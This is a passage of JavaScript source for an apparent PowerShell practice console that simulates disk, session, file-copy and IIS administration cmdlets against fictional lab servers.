      if (cls === 'win32_logicaldisk') { var u = self.diskUse(h); var disks = [{ __type: 'Disk', DeviceID: 'C:', DriveType: 3, ProviderName: '', VolumeName: '', Size: u.size, FreeSpace: u.free, SystemName: h }];
        if (h === 'LAB-SQL01') disks.push({ __type: 'Disk', DeviceID: 'D:', DriveType: 3, ProviderName: '', VolumeName: 'SQLData', Size: 214748364800, FreeSpace: 47244640256, SystemName: h });
        var flt = toStr(b.get('Filter') || ''); var m = /DeviceID\s*=\s*'([A-Z]:)'/i.exec(flt); if (m) disks = disks.filter(function (d) { return d.DeviceID.toLowerCase() === m[1].toLowerCase(); });
        return disks; }
      var r = _cimSA.call(self, b, input, ctx);
      toArr(r).forEach(function (o) { if (o && o.__type === 'OS') { o.CSName = h; o.LastBootUpTime = self.bootTime(h); } if (o && o.Name === COMPUTER) o.Name = h; });
      return r;
    });
  };
  function gb(n) { return Math.round(n / 1073741824 * 100) / 100; }
  def('Get-PSDrive', 'Gets the drives you can use, with used and free space for disks.', function (b) {
    var u = this.diskUse(curHost(this)), list = [['Alias', '', '', 'Alias', ''], ['C', gb(u.used), gb(u.free), 'FileSystem', 'C:\\'], ['Cert', '', '', 'Certificate', '\\'], ['Env', '', '', 'Environment', ''],
      ['Function', '', '', 'Function', ''], ['HKCU', '', '', 'Registry', 'HKEY_CURRENT_USER'], ['HKLM', '', '', 'Registry', 'HKEY_LOCAL_MACHINE'], ['Variable', '', '', 'Variable', ''], ['WSMan', '', '', 'WSMan', '']];
    if (curHost(this) === 'LAB-SQL01') list.splice(2, 0, ['D', 156.0, 44.0, 'FileSystem', 'D:\\']);
    var out = list.map(function (d) { var o = { __type: 'PSDrive', Name: d[0], 'Used (GB)': d[1], 'Free (GB)': d[2], Provider: d[3], Root: d[4] }; if (d[3] === 'FileSystem') { o.Used = Math.round(d[1] * 1073741824); o.Free = Math.round(d[2] * 1073741824); } return o; });
    var n = b.get('Name', 0), pv = b.get('PSProvider');
    if (n !== undefined) { var r = toArr(n).map(wildToRe); out = out.filter(function (d) { return r.some(function (x) { return x.test(d.Name); }); }); if (!out.length) this.nonTerm("Get-PSDrive : Cannot find drive. A drive with the name '" + toStr(n) + "' does not exist.", ctxFor(b)); }
    if (pv !== undefined) out = out.filter(function (d) { return wildToRe(pv).test(d.Provider); });
    return out;
  });
  def('Get-Volume', 'Lists the disk volumes (drive letters) with their free space.', function (b) {
    var self = this;
    return eachHost(this, b, 'Get-Volume', function (h) {
      var u = self.diskUse(h), fmt = function (n) { return gb(n).toFixed(2) + ' GB'; };
      var v = [{ __type: 'Volume', DriveLetter: 'C', FriendlyName: '', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: fmt(u.free), Size: fmt(u.size) }];
      if (h === 'LAB-SQL01') v.push({ __type: 'Volume', DriveLetter: 'D', FriendlyName: 'SQLData', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: '44.00 GB', Size: '200.00 GB' });
      v.push({ __type: 'Volume', DriveLetter: '', FriendlyName: 'Recovery', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: '87.52 MB', Size: '524 MB' });
      return v;
    });
  });
  def('Restart-Computer', 'Restarts a computer. Use -WhatIf first, and plan reboots so nothing is missed.', function (b) {
    var self = this;
    return eachHost(this, b, 'Restart-Computer', function (h) {
      if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Enable the Remote shutdown access rights and restart the computer." on target "' + h + '".'); return []; }
      if (h === COMPUTER && !b.has('ComputerName')) throw new PSError('Restart-Computer : The practice console will not restart the computer you are working on. Name a lab server with -ComputerName, or use -WhatIf.');
      var r = self.registry(), k = 'hklm:\\software\\microsoft\\windows\\currentversion\\component based servicing\\rebootpending'; delete r[k];
      self._boot = self._boot || {}; self._boot[h] = new Date();
      self.emitText(h + ' restarted and is answering again. (Simulated: a real restart takes a few minutes.)', 'note');
      return [];
    });
  });

  // ---- sessions and copying to other servers ----
  Session.prototype.psSessions = function () { if (!this._pss) this._pss = []; return this._pss; };
  DEFAULT_PROPS.PSSession = ['Id', 'Name', 'ComputerName', 'ComputerType', 'State', 'ConfigurationName', 'Availability'];
  def('New-PSSession', 'Opens a lasting connection to another computer, for running commands and copying files.', function (b) {
    var self = this, out = [];
    toArr(b.get('ComputerName', 0) || []).forEach(function (n) {
      if (!labHost(n)) { self.nonTerm('New-PSSession : [' + toStr(n) + '] Connecting to remote server ' + toStr(n) + ' failed with the following error message : WinRM cannot process the request. The computer name could not be resolved.', ctxFor(b)); return; }
      var list = self.psSessions(), id = list.reduce(function (m, x) { return Math.max(m, x.Id); }, 0) + 1;
      var s = { __type: 'PSSession', Id: id, Name: 'WinRM' + id, ComputerName: toStr(n).split('.')[0].toUpperCase(), ComputerType: 'RemoteMachine', State: 'Opened', ConfigurationName: 'Microsoft.PowerShell', Availability: 'Available' };
      list.push(s); out.push(s);
    });
    return out;
  });
  def('Get-PSSession', 'Lists the sessions you have open to other computers.', function () { return this.psSessions().slice(); });
  def('Remove-PSSession', 'Closes sessions to other computers when you are done with them.', function (b, input) {
    var self = this, targets = flat(toArr(b.get('Session', 0) || []).concat(input || [])).filter(function (s) { return s && s.__type === 'PSSession'; });
    if (b.has('ComputerName')) { var cn = toArr(b.get('ComputerName')).map(function (x) { return toStr(x).toUpperCase(); }); targets = targets.concat(this.psSessions().filter(function (s) { return cn.indexOf(s.ComputerName) >= 0; })); }
    targets.forEach(function (s) { s.State = 'Closed'; s.Availability = 'None'; });
    this._pss = this.psSessions().filter(function (s) { return targets.indexOf(s) < 0; });
    void self; return [];
  });
  function sessionsOf(b, name) {
    return flat(toArr(b.get(name))).filter(function (s) { return s && s.__type === 'PSSession'; });
  }
  function bWithComputers(b, names) {
    var nb = Object.create(b);
    nb.has = function (n) { return /^computername$/i.test(n) || (!/^session$/i.test(n) && b.has(n)); };
    nb.get = function (n, pos) { if (/^computername$/i.test(n)) return names; return b.get(n, pos); };
    return nb;
  }
  var _invokeCommandSA = COMMANDS['invoke-command'].impl;
  COMMANDS['invoke-command'].impl = function (b, input, ctx) {
    if (b.has('Session')) {
      var ss = sessionsOf(b, 'Session');
      if (ss.some(function (s) { return s.State !== 'Opened'; })) throw new PSError('Invoke-Command : Because the session state for session ' + ss.filter(function (s) { return s.State !== 'Opened'; })[0].Name + ' is not equal to Open, you cannot run a command in the session.');
      return _invokeCommandSA.call(this, bWithComputers(b, ss.map(function (s) { return s.ComputerName; })), input, ctx);
    }
    return _invokeCommandSA.call(this, b, input, ctx);
  };
  function copyTree(session, srcNode, destPath, recurse) {
    // destPath is already resolved. Copies a file, or a folder (and its contents with -Recurse).
    var fs = session.fs, clone = function (n, p) { var c = {}; for (var k in n) c[k] = n[k]; c.path = p; c.mtime = n.mtime; fs[p.toLowerCase()] = c; return c; };
    var parent = session.parentOf(destPath);
    if (!fs[parent.toLowerCase()]) throw new PSError("Copy-Item : Could not find a part of the path '" + destPath + "'.");
    clone(srcNode, destPath);
    if (srcNode.type === 'dir' && recurse) {
      var pre = srcNode.path.toLowerCase() + '\\', n = 0;
      Object.keys(fs).filter(function (k) { return k.indexOf(pre) === 0; }).sort().forEach(function (k) { clone(fs[k], destPath + fs[k].path.substr(srcNode.path.length)); n++; });
      return n;
    }
    return 1;
  }
  var _copyItemSA = COMMANDS['copy-item'].impl;
  COMMANDS['copy-item'].impl = function (b, input, ctx) {
    var to = b.has('ToSession'), from = b.has('FromSession');
    if (!to && !from) return _copyItemSA.call(this, b, input, ctx);
    var self = this, ss = sessionsOf(b, to ? 'ToSession' : 'FromSession');
    if (!ss.length) throw new PSError("Copy-Item : Cannot bind parameter '" + (to ? 'ToSession' : 'FromSession') + "'. Give it a session from New-PSSession, like: $s = New-PSSession -ComputerName LAB-WEB02");
    var src = toStr(b.get('Path', 0)), dst = toStr(b.get('Destination', 1));
    ss.forEach(function (s) {
      var srcNode, destResolved;
      if (to) { srcNode = self.node(src); destResolved = withHost(self, s.ComputerName, function () { return self.resolvePath(dst); }); }
      else { srcNode = withHost(self, s.ComputerName, function () { return self.node(src); }); destResolved = self.resolvePath(dst); }
      if (!srcNode) { self.nonTerm("Copy-Item : Cannot find path '" + src + "' because it does not exist." + (from ? ' (on ' + s.ComputerName + ')' : ''), ctxFor(b)); return; }
      var existing = self.fs[destResolved.toLowerCase()];
      if (existing && existing.type === 'dir') destResolved = destResolved.replace(/\\$/, '') + '\\' + self.leafOf(srcNode.path);
      if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Copy ' + (srcNode.type === 'dir' ? 'Directory' : 'File') + '" on target "Item: ' + srcNode.path + ' Destination: ' + dst + ' on ' + s.ComputerName + '".'); return; }
      copyTree(self, srcNode, destResolved, b.sw('Recurse'));
    });
    return [];
  };

  // ---- IIS: sites, app pools, bindings (per server) ----
  Session.prototype.iis = function (h) {
    this._iis = this._iis || {};
    if (h === 'LAB-SQL01') return null;
    if (!this._iis[h]) {
      var host = h.toLowerCase() + '.lab.local', thumb = h === 'LAB-WEB02' ? '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E' : '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D';
      this._iis[h] = {
        sites: [
          { Name: 'Default Web Site', ID: 1, State: 'Started', PhysicalPath: '%SystemDrive%\\inetpub\\wwwroot', pool: 'DefaultAppPool', logDir: 'W3SVC1', bindings: [{ protocol: 'http', bindingInformation: '*:80:', sslFlags: 0, certificateHash: '', certificateStoreName: '' }] },
          { Name: 'LabApp', ID: 2, State: 'Started', PhysicalPath: 'C:\\inetpub\\LabApp', pool: 'LabAppPool', logDir: 'W3SVC2', bindings: [{ protocol: 'http', bindingInformation: '*:8080:', sslFlags: 0, certificateHash: '', certificateStoreName: '' },
            { protocol: 'https', bindingInformation: '*:443:' + host, sslFlags: 1, certificateHash: thumb, certificateStoreName: 'My' }] }
        ],
        pools: [{ Name: 'DefaultAppPool', State: 'Started', ManagedRuntimeVersion: 'v4.0', ManagedPipelineMode: 'Integrated', StartMode: 'OnDemand' },
          { Name: 'LabAppPool', State: h === 'LAB-WEB02' ? 'Stopped' : 'Started', ManagedRuntimeVersion: 'v4.0', ManagedPipelineMode: 'Integrated', StartMode: 'OnDemand' }]
      };
    }
    return this._iis[h];
  };
  function iisOf(session, cmdName) {
    var h = curHost(session), st = session.iis(h);
    if (!st) throw new PSError("The term '" + cmdName + "' is not recognized as the name of a cmdlet, function, script file, or operable program. (" + h + ' is a SQL server: IIS and its PowerShell modules are not installed there.)');
    return st;
  }
  function bindText(bd) { return bd.protocol + ' ' + bd.bindingInformation + (bd.sslFlags & 1 ? ' sslFlags=Sni' : ''); }
  function siteObj(s, h) {
    var o = { __type: 'IISSite', Name: s.Name, ID: s.ID, State: s.State, PhysicalPath: s.PhysicalPath, Bindings: s.bindings.map(bindText), ApplicationPool: s.pool };
    Object.defineProperty(o, '__site', { value: s, enumerable: false }); Object.defineProperty(o, '__host', { value: h, enumerable: false });
    return o;
  }
  DEFAULT_PROPS.IISSite = ['Name', 'ID', 'State', { label: 'Physical Path', get: function (o) { return o.PhysicalPath; } }, { label: 'Bindings', get: function (o) { return toArr(o.Bindings).join(', '); } }];
  function poolObj(p) { var o = { __type: 'IISAppPool', Name: p.Name, Status: p.State, State: p.State, ManagedRuntimeVersion: p.ManagedRuntimeVersion, ManagedPipelineMode: p.ManagedPipelineMode, StartMode: p.StartMode }; Object.defineProperty(o, '__pool', { value: p, enumerable: false }); return o; }
  DEFAULT_PROPS.IISAppPool = ['Name', 'Status', { label: 'CLR Ver', get: function (o) { return o.ManagedRuntimeVersion; } }, { label: 'Pipeline Mode', get: function (o) { return o.ManagedPipelineMode; } }, { label: 'Start Mode', get: function (o) { return o.StartMode; } }];
  function bindObj(bd, site) {
    var o = { __type: 'WebBinding', protocol: bd.protocol, bindingInformation: bd.bindingInformation, sslFlags: bd.sslFlags, certificateHash: bd.certificateHash, certificateStoreName: bd.certificateStoreName, ItemXPath: "/system.applicationHost/sites/site[@name='" + site.Name + "' and @id='" + site.ID + "']" };
    Object.defineProperty(o, '__bind', { value: bd, enumerable: false }); return o;
  }
  DEFAULT_PROPS.WebBinding = ['protocol', 'bindingInformation', 'sslFlags'];
  function findSite(st, n, cmdName) { var s = st.sites.filter(function (x) { return x.Name.toLowerCase() === toStr(n).toLowerCase(); })[0]; if (!s && cmdName) throw new PSError(cmdName + " : Web site '" + toStr(n) + "' does not exist."); return s; }
  function findPool(st, n, cmdName) { var p = st.pools.filter(function (x) { return x.Name.toLowerCase() === toStr(n).toLowerCase(); })[0]; if (!p && cmdName) throw new PSError(cmdName + " : Cannot find an application pool named '" + toStr(n) + "'."); return p; }
  function sitesCmd(cmdName) {
    return function (b) {
      var self = this, n = b.get('Name', 0);
      return eachHost(this, b, cmdName, function (h) {
        var st = iisOf(self, cmdName), list = st.sites;
        if (n !== undefined) { var r = toArr(n).map(wildToRe); list = list.filter(function (s) { return r.some(function (x) { return x.test(s.Name); }); }); if (!list.length) { var wmsg = cmdName + " : Web site '" + toStr(n) + "' does not exist."; if (cmdName === 'Get-IISSite') { if (!/^(silentlycontinue|ignore)$/i.test(toStr(b.get('WarningAction') || ''))) self.warn("Web site '" + toStr(n) + "' does not exist."); } else self.nonTerm(wmsg, ctxFor(b)); } }
        return list.map(function (s) { return siteObj(s, h); });
      });
    };
  }
  def('Get-IISSite', 'Lists the IIS sites with their state, folder and bindings (IISAdministration module).', sitesCmd('Get-IISSite'));
  def('Get-Website', 'Lists the IIS sites (the older WebAdministration module; Get-IISSite is the newer way).', sitesCmd('Get-Website'));
  def('Get-IISAppPool', 'Lists the IIS application pools and whether each is started (IISAdministration module).', function (b) {
    var self = this, n = b.get('Name', 0);
    return eachHost(this, b, 'Get-IISAppPool', function () {
      var st = iisOf(self, 'Get-IISAppPool'), list = st.pools;
      if (n !== undefined) { var r = toArr(n).map(wildToRe); list = list.filter(function (p) { return r.some(function (x) { return x.test(p.Name); }); }); }
      return list.map(poolObj);
    });
  });
  function parseBindingInfo(info) { var m = /^([^:]*):(\d+):(.*)$/.exec(toStr(info)); if (!m) throw new PSError("New-IISSite : The binding information '" + toStr(info) + "' is not valid. It looks like IP:port:hostname, for example *:8081: or *:443:lab-web01.lab.local"); return m; }
  function addSite(session, st, name, path, bindings, pool) {
    if (findSite(st, name)) throw new PSError("Cannot add duplicate collection entry of type 'site' with unique key attribute 'name' set to '" + name + "'. (That site already exists.)");
    var used = {}; st.sites.forEach(function (s) { s.bindings.forEach(function (bd) { used[bd.protocol + '|' + bd.bindingInformation.toLowerCase()] = s.Name; }); });
    bindings.forEach(function (bd) { if (used[bd.protocol + '|' + bd.bindingInformation.toLowerCase()]) throw new PSError("The binding '" + bd.bindingInformation + "' is already used by site '" + used[bd.protocol + '|' + bd.bindingInformation.toLowerCase()] + "'. Pick another port or host name."); });
    var id = st.sites.reduce(function (m, x) { return Math.max(m, x.ID); }, 0) + 1;
    var s = { Name: name, ID: id, State: 'Started', PhysicalPath: path, pool: pool || 'DefaultAppPool', logDir: 'W3SVC' + id, bindings: bindings };
    st.sites.push(s); return s;
  }
  def('New-IISSite', 'Creates an IIS site with a folder and a binding (IISAdministration module).', function (b) {
    var st = iisOf(this, 'New-IISSite'), name = toStr(b.get('Name', 0)), path = toStr(b.get('PhysicalPath', 1)), info = toStr(b.get('BindingInformation', 2)), proto = toStr(b.get('Protocol') || 'http').toLowerCase();
    if (!name || !path || !info) throw new PSError('New-IISSite needs -Name, -PhysicalPath and -BindingInformation, like: New-IISSite -Name LabTest -PhysicalPath C:\\inetpub\\LabTest -BindingInformation "*:8081:"');
    parseBindingInfo(info);
    if (!this.node(path)) this.warn('The folder ' + path + ' does not exist yet. IIS will create the site, but it will show an error until the folder is there.');
    var bd = { protocol: proto, bindingInformation: info, sslFlags: /sni/i.test(toStr(b.get('SslFlag') || '')) ? 1 : 0, certificateHash: toStr(b.get('CertificateThumbPrint') || ''), certificateStoreName: b.has('CertificateThumbPrint') ? 'My' : '' };
    var s = addSite(this, st, name, path, [bd]);
    return siteObj(s, curHost(this));
  });
  def('New-Website', 'Creates an IIS site (the older WebAdministration module), with a port and an app pool.', function (b) {
    var st = iisOf(this, 'New-Website'), name = toStr(b.get('Name', 0)), port = b.has('Port') ? Number(b.get('Port')) : 80, path = toStr(b.get('PhysicalPath') || ''), pool = b.has('ApplicationPool') ? toStr(b.get('ApplicationPool')) : 'DefaultAppPool';
    if (!name || !path) throw new PSError('New-Website needs -Name and -PhysicalPath, like: New-Website -Name LabTest -Port 8081 -PhysicalPath C:\\inetpub\\LabTest -ApplicationPool LabTestPool');
    if (!findPool(st, pool)) throw new PSError("New-Website : Cannot find an application pool named '" + pool + "'. Create it first with New-WebAppPool.");
    var s = addSite(this, st, name, path, [{ protocol: 'http', bindingInformation: '*:' + port + ':' + toStr(b.get('HostHeader') || ''), sslFlags: 0, certificateHash: '', certificateStoreName: '' }], pool);
    return siteObj(s, curHost(this));
  });
  def('Remove-IISSite', 'Deletes an IIS site (its files stay on disk).', function (b) {
    var st = iisOf(this, 'Remove-IISSite'), n = toStr(b.get('Name', 0)); findSite(st, n, 'Remove-IISSite');
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Remove-IISSite" on target "' + n + '".'); return []; }
    st.sites = st.sites.filter(function (s) { return s.Name.toLowerCase() !== n.toLowerCase(); }); return [];
  });
  function siteState(start) { return function (b) { var st = iisOf(this, start ? 'Start-IISSite' : 'Stop-IISSite'), s = findSite(st, b.get('Name', 0), start ? 'Start-IISSite' : 'Stop-IISSite'); s.State = start ? 'Started' : 'Stopped'; return []; }; }
  def('Start-IISSite', 'Starts an IIS site.', siteState(true));
  def('Stop-IISSite', 'Stops an IIS site, so it stops answering.', siteState(false));
  def('New-WebAppPool', 'Creates an IIS application pool.', function (b) {
    var st = iisOf(this, 'New-WebAppPool'), n = toStr(b.get('Name', 0));
    if (findPool(st, n)) throw new PSError("New-WebAppPool : Cannot add duplicate collection entry of type 'add' with unique key attribute 'name' set to '" + n + "'. (That app pool already exists.)");
    var p = { Name: n, State: 'Started', ManagedRuntimeVersion: 'v4.0', ManagedPipelineMode: 'Integrated', StartMode: 'OnDemand' }; st.pools.push(p);
    return { __type: 'PSCustomObject', Name: p.Name, State: p.State, Applications: '' };
  });
  def('Remove-WebAppPool', 'Deletes an IIS application pool.', function (b) { var st = iisOf(this, 'Remove-WebAppPool'), n = toStr(b.get('Name', 0)); findPool(st, n, 'Remove-WebAppPool'); st.pools = st.pools.filter(function (p) { return p.Name.toLowerCase() !== n.toLowerCase(); }); return []; });
  def('Get-WebAppPoolState', 'Shows whether an IIS application pool is started or stopped.', function (b) {
    var self = this, n = b.get('Name', 0);
    return eachHost(this, b, 'Get-WebAppPoolState', function () { var p = findPool(iisOf(self, 'Get-WebAppPoolState'), n, 'Get-WebAppPoolState'); return { __type: 'PSCustomObject', Value: p.State }; });
  });
  Session.prototype.labAppHealthy = function (h) {
    var path = withHost(this, h, function () { return this.resolvePath('C:\\inetpub\\LabApp\\appsettings.json'); }.bind(this)), n = this.fs[path.toLowerCase()];
    try { return n && JSON.parse(n.content).Database.Name === 'LabApp'; } catch (e) { return false; }
  };
  function poolAction(cmdName, fn) {
    return function (b) {
      var self = this, n = b.get('Name', 0);
      return eachHost(this, b, cmdName, function (h) {
        var st = iisOf(self, cmdName), p = findPool(st, n, cmdName);
        if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "' + cmdName + '" on target "' + p.Name + '".'); return []; }
        fn(self, p, h); return [];
      });
    };
  }
  def('Start-WebAppPool', 'Starts an IIS application pool.', poolAction('Start-WebAppPool', function (s, p) { p.State = 'Started'; }));
  def('Stop-WebAppPool', 'Stops an IIS application pool; its sites answer 503 until it starts again.', poolAction('Stop-WebAppPool', function (s, p) { p.State = 'Stopped'; }));
  def('Restart-WebAppPool', 'Recycles an IIS application pool: starts fresh worker processes without stopping the rest of IIS.', poolAction('Restart-WebAppPool', function (s, p) {
    if (p.State !== 'Started') throw new PSError("Restart-WebAppPool : The object identifier does not represent a valid object. (The pool '" + p.Name + "' is stopped: start it with Start-WebAppPool.)");
  }));
  def('Get-WebBinding', 'Lists the bindings of IIS sites: protocol, IP, port and host name (WebAdministration module).', function (b) {
    var self = this, n = b.get('Name', 0), proto = b.get('Protocol'), port = b.get('Port');
    return eachHost(this, b, 'Get-WebBinding', function () {
      var st = iisOf(self, 'Get-WebBinding'), out = [];
      st.sites.forEach(function (s) {
        if (n !== undefined && s.Name.toLowerCase() !== toStr(n).toLowerCase()) return;
        s.bindings.forEach(function (bd) { if (proto !== undefined && bd.protocol !== toStr(proto).toLowerCase()) return; if (port !== undefined && bd.bindingInformation.split(':')[1] !== toStr(port)) return; out.push(bindObj(bd, s)); });
      });
      return out;
    });
  });
  def('New-WebBinding', 'Adds a binding to an IIS site (WebAdministration module).', function (b) {
    var st = iisOf(this, 'New-WebBinding'), s = findSite(st, b.get('Name', 0), 'New-WebBinding'), proto = toStr(b.get('Protocol') || 'http').toLowerCase();
    var info = toStr(b.get('IPAddress') || '*') + ':' + toStr(b.get('Port') || (proto === 'https' ? 443 : 80)) + ':' + toStr(b.get('HostHeader') || '');
    s.bindings.push({ protocol: proto, bindingInformation: info, sslFlags: Number(b.get('SslFlags') || 0), certificateHash: '', certificateStoreName: '' }); return [];
  });
  def('New-IISSiteBinding', 'Adds a binding to an IIS site, with a certificate for https (IISAdministration module).', function (b) {
    var st = iisOf(this, 'New-IISSiteBinding'), s = findSite(st, b.get('Name', 0), 'New-IISSiteBinding'), info = toStr(b.get('BindingInformation', 1)), proto = toStr(b.get('Protocol') || 'http').toLowerCase();
    parseBindingInfo(info);
    if (s.bindings.some(function (x) { return x.protocol === proto && x.bindingInformation.toLowerCase() === info.toLowerCase(); })) throw new PSError("New-IISSiteBinding : Binding '" + info + "' already exists on site '" + s.Name + "'. Remove it first with Remove-IISSiteBinding.");
    var th = toStr(b.get('CertificateThumbPrint') || '').toUpperCase();
    if (proto === 'https' && th && !this.certs.some(function (c) { return c.Thumbprint === th; })) throw new PSError("New-IISSiteBinding : The certificate with thumbprint '" + th + "' was not found in Cert:\\LocalMachine\\My on " + curHost(this) + '.');
    s.bindings.push({ protocol: proto, bindingInformation: info, sslFlags: /sni/i.test(toStr(b.get('SslFlag') || '')) ? 1 : 0, certificateHash: th, certificateStoreName: th ? 'My' : '' }); return [];
  });
  def('Remove-IISSiteBinding', 'Removes a binding from an IIS site (IISAdministration module).', function (b) {
    var st = iisOf(this, 'Remove-IISSiteBinding'), s = findSite(st, b.get('Name', 0), 'Remove-IISSiteBinding'), info = toStr(b.get('BindingInformation', 1)).toLowerCase(), proto = toStr(b.get('Protocol') || '').toLowerCase();
    var before = s.bindings.length; s.bindings = s.bindings.filter(function (x) { return !(x.bindingInformation.toLowerCase() === info && (!proto || x.protocol === proto)); });
    if (s.bindings.length === before) this.nonTerm("Remove-IISSiteBinding : Binding '" + b.get('BindingInformation', 1) + "' was not found on site '" + s.Name + "'.", ctxFor(b));
    return [];
  });
  def('iisreset', 'Stops and restarts all of IIS on this server (an older program). Recycling one app pool is usually gentler.', function () {
    var st = iisOf(this, 'iisreset'), self = this, h = curHost(this);
    st.pools.forEach(function (p) { p.State = 'Started'; if (p.Name === 'LabAppPool' && !self.labAppHealthy(h)) p.State = 'Started'; });
    return ['', 'Attempting stop...', 'Internet services successfully stopped', 'Attempting start...', 'Internet services successfully restarted'];
  }, { app: true });
  // Items under IIS:\ (WebAdministration), for reading and setting a site's app pool
  var _setItemPropertySA = COMMANDS['set-itemproperty'].impl;
  COMMANDS['set-itemproperty'].impl = function (b, input, ctx) {
    var p = toStr(b.get('Path', 0));
    if (!/^iis:/i.test(p)) return _setItemPropertySA.call(this, b, input, ctx);
    var st = iisOf(this, 'Set-ItemProperty'), m = /^iis:\\sites\\(.+)$/i.exec(p.replace(/\//g, '\\')), n = toStr(b.get('Name', 1)), v = toStr(b.get('Value', 2));
    if (!m) throw new PSError('Set-ItemProperty : The practice console knows IIS:\\Sites\\<site name> here. Try other IIS: paths on your lab machine.');
    var s = findSite(st, m[1], 'Set-ItemProperty');
    if (/^applicationpool$/i.test(n)) { if (!findPool(st, v)) throw new PSError("Set-ItemProperty : Cannot find an application pool named '" + v + "'."); s.pool = v; return []; }
    if (/^physicalpath$/i.test(n)) { s.PhysicalPath = v; return []; }
    throw new PSError('Set-ItemProperty : The practice console can set applicationPool or physicalPath on a site.');
  };
  var _getItemPropertySA2 = COMMANDS['get-itemproperty'].impl;
  COMMANDS['get-itemproperty'].impl = function (b, input, ctx) {
    var p = toStr(b.get('Path', 0));
    if (!/^iis:/i.test(p)) return _getItemPropertySA2.call(this, b, input, ctx);
    var st = iisOf(this, 'Get-ItemProperty'), m = /^iis:\\sites\\(.+)$/i.exec(p.replace(/\//g, '\\'));
    if (!m) throw new PSError('Get-ItemProperty : The practice console knows IIS:\\Sites\\<site name> here.');
    var s = findSite(st, m[1], 'Get-ItemProperty'), n = b.get('Name', 1);
    if (n !== undefined && /^applicationpool$/i.test(toStr(n))) return s.pool;
    if (n !== undefined && /^physicalpath$/i.test(toStr(n))) return s.PhysicalPath;
    return { __type: 'PSCustomObject', name: s.Name, id: s.ID, state: s.State, physicalPath: s.PhysicalPath, applicationPool: s.pool };
  };
  var _gciSA = COMMANDS['get-childitem'].impl;
  COMMANDS['get-childitem'].impl = function (b, input, ctx) {
    var p = b.get('Path', 0);
    if (p === undefined || !/^iis:/i.test(toStr(p))) return _gciSA.call(this, b, input, ctx);
    var st = iisOf(this, 'Get-ChildItem'), q = toStr(p).replace(/\//g, '\\').replace(/\\$/, '').toLowerCase();
    if (q === 'iis:\\sites') return st.sites.map(function (s) { return siteObj(s, curHost(this)); }, this);
    if (q === 'iis:\\apppools') return st.pools.map(poolObj);
    if (q === 'iis:' || q === 'iis:\\') return ['AppPools', 'Sites', 'SslBindings'].map(function (x) { return { __type: 'PSCustomObject', Name: x }; });
    throw new PSError('Get-ChildItem : The practice console knows IIS:\\Sites and IIS:\\AppPools.');
  };
  // appcmd.exe
  def('appcmd', 'The command-line tool for IIS settings (C:\\Windows\\System32\\inetsrv\\appcmd.exe). Output is text.', function (b) {
    var st = iisOf(this, 'appcmd'), a = appArgs(this, b), verb = (a[0] || '').toLowerCase(), obj = (a[1] || '').toLowerCase();
    function opt(n) { var re = new RegExp('^[/-]' + n.replace(/\./g, '\\.') + ':(.*)$', 'i'), hit = a.filter(function (x) { return re.test(x); })[0]; return hit ? re.exec(hit)[1].replace(/^"|"$/g, '') : undefined; }
    var siteLine = function (s) { return 'SITE "' + s.Name + '" (id:' + s.ID + ',bindings:' + s.bindings.map(function (bd) { return bd.protocol + '/' + bd.bindingInformation; }).join(',') + ',state:' + s.State + ')'; };
    var poolLine = function (p) { return 'APPPOOL "' + p.Name + '" (MgdVersion:' + p.ManagedRuntimeVersion + ',MgdMode:' + p.ManagedPipelineMode + ',state:' + p.State + ')'; };
    if (verb === 'list' && (obj === 'site' || obj === 'sites')) { var sn = a[2] && !/^\//.test(a[2]) ? a[2].toLowerCase() : null; return st.sites.filter(function (s) { return !sn || s.Name.toLowerCase() === sn; }).map(siteLine); }
    if (verb === 'list' && (obj === 'apppool' || obj === 'apppools')) { var pn = a[2] && !/^\//.test(a[2]) ? a[2].toLowerCase() : null; return st.pools.filter(function (p) { return !pn || p.Name.toLowerCase() === pn; }).map(poolLine); }
    if (verb === 'list' && (obj === 'app' || obj === 'apps')) return st.sites.map(function (s) { return 'APP "' + s.Name + '/" (applicationPool:' + s.pool + ')'; });
    if (verb === 'add' && obj === 'apppool') { var n = opt('name'); if (!n) return ['ERROR ( message:Missing /name. Example: appcmd add apppool /name:LabTestPool )']; if (findPool(st, n)) return ['ERROR ( hresult:800700b7, message:Failed to add duplicate collection element "' + n + '". )']; st.pools.push({ Name: n, State: 'Started', ManagedRuntimeVersion: 'v4.0', ManagedPipelineMode: 'Integrated', StartMode: 'OnDemand' }); return ['APPPOOL object "' + n + '" added']; }
    if (verb === 'add' && obj === 'site') {
      var nm = opt('name'), pp = opt('physicalPath'), bi = opt('bindings');
      if (!nm || !pp || !bi) return ['ERROR ( message:Add a site with /name, /physicalPath and /bindings, like: appcmd add site /name:LabTest /physicalPath:C:\\inetpub\\LabTest /bindings:http/*:8082: )'];
      var mm = /^(https?)\/(.+)$/i.exec(bi); if (!mm) return ['ERROR ( message:Bindings look like http/*:8082: )'];
      try { var s2 = addSite(this, st, nm, pp, [{ protocol: mm[1].toLowerCase(), bindingInformation: mm[2], sslFlags: 0, certificateHash: '', certificateStoreName: '' }]); } catch (e) { return ['ERROR ( message:' + e.message + ' )']; }
      return ['SITE object "' + nm + '" added', 'APP object "' + nm + '/" added', 'VDIR object "' + nm + '/" added'];
    }
    if (verb === 'set' && obj === 'app') {
      var target = (a[2] || '').replace(/^"|"$/g, ''), poolName = opt('applicationPool'), site = findSite(st, target.replace(/\/$/, ''));
      if (!site) return ['ERROR ( message:Cannot find APP object with identifier "' + target + '". )'];
      if (!poolName || !findPool(st, poolName)) return ['ERROR ( message:Give an existing pool, like /applicationPool:LabTestPool )'];
      site.pool = poolName; return ['APP object "' + site.Name + '/" changed'];
    }
    if ((verb === 'start' || verb === 'stop' || verb === 'recycle') && obj === 'apppool') {
      var pn2 = (opt('apppool.name') || a[2] || '').replace(/^"|"$/g, ''), p2 = findPool(st, pn2);
      if (!p2) return ['ERROR ( message:Cannot find APPPOOL object with identifier "' + pn2 + '". )'];
